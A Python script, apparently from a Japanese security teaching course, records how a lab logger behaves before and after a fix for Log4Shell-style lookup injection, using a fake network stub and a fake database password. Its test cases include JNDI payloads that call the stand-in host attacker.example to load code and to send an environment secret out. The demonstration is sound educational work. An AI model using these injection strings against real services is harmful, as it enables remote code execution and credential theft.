"""Lab24 のロガーを、直す前（exercise.py）と直した後（solution.py）で実際に動かして記録する。

外のサーバーは偽物（FakeNet。取りに来た URL を覚えるだけで、本物の通信はしない）。設定値の DB_PASSWORD も作り物。
  1. ふつうのアクセス：User-Agent が Mozilla/5.0
  2. 攻撃：User-Agent に ${jndi:ldap://attacker.example/a}（偽のサーバーはプログラム＝関数を返す）
  3. 秘密を外へ：User-Agent に ${jndi:ldap://attacker.example/${env:DB_PASSWORD}}
  4. クイズ用：ページのパスに ${env:DB_PASSWORD}
を記録する。結果は videos/recorded/lab24.json。

    python3 -I videos/scripts/record-lab24.py
"""
import importlib.util
import json
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
LAB = ROOT / "labs" / "lab24_log_lookup"
OUT = ROOT / "videos" / "recorded" / "lab24.json"
ENV = {"DB_PASSWORD": "fake-db-pass"}


def load(name):
    spec = importlib.util.spec_from_file_location(f"lab24_{name}", LAB / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class FakeNet:
    def __init__(self):
        self.calls, self.ran = [], []

    def fetch(self, url: str):
        self.calls.append(url)
        if url == "ldap://attacker.example/a":
            return lambda: self.ran.append("攻撃者のプログラムが動いた") or "done"
        return ""


CASES = [
    ("normal", "/", "Mozilla/5.0"),
    ("attack", "/", "${jndi:ldap://attacker.example/a}"),
    ("leak", "/", "${jndi:ldap://attacker.example/${env:DB_PASSWORD}}"),
    ("quiz", "/${env:DB_PASSWORD}", "Mozilla/5.0"),
]

record = {"env": ENV, "cases": {k: {"path": p, "ua": ua} for k, p, ua in CASES}}
for name in ("exercise", "solution"):
    m = load(name)
    side = {}
    for key, path, ua in CASES:
        net = FakeNet()
        log = m.Logger(ENV, net.fetch)
        status = m.handle_request(log, path, ua)
        side[key] = {"status": status, "log": log.lines, "calls": net.calls, "ran": net.ran}
    record[name] = side

OUT.write_text(json.dumps(record, ensure_ascii=False, indent=2) + "\n")
print(json.dumps(record, ensure_ascii=False, indent=1))
